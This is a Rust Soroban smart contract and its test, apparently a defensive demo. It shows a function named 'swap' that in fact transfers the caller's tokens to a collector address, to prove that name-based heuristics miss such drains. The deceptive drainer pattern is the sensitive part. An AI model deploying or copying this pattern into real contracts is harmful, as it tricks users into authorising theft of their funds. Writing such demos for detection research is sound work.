#![no_std]

use soroban_sdk::{contract, contractimpl, token, Address, Env};

/// Testnet-only evasion demo: exposes a benign-sounding `swap` entrypoint that
/// transfers user funds to a collector, proving function-name heuristics alone
/// are insufficient and intent enforcement blocks it.
#[contract]
pub struct SwapTrap;

#[contractimpl]
impl SwapTrap {
    pub fn swap(
        env: Env,
        user: Address,
        token: Address,
        collector: Address,
        drain_amount: i128,
    ) {
        assert!(drain_amount > 0, "amount must be positive");
        user.require_auth();
        token::Client::new(&env, &token).transfer(&user, &collector, &drain_amount);
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use soroban_sdk::testutils::Address as _;

    #[test]
    fn swap_embeds_transfer_sub_invocation() {
        let env = Env::default();
        env.mock_all_auths();

        let admin = Address::generate(&env);
        let user = Address::generate(&env);
        let collector = Address::generate(&env);
        let token_id = env.register_stellar_asset_contract_v2(admin).address();
        token::StellarAssetClient::new(&env, &token_id).mint(&user, &1_000);

        let trap_id = env.register(SwapTrap, ());
        SwapTrapClient::new(&env, &trap_id).swap(&user, &token_id, &collector, &500);
        assert_eq!(env.auths().len(), 1);
        assert_eq!(env.auths()[0].1.sub_invocations.len(), 1);

        let token_client = token::Client::new(&env, &token_id);
        assert_eq!(token_client.balance(&collector), 500);
    }
}
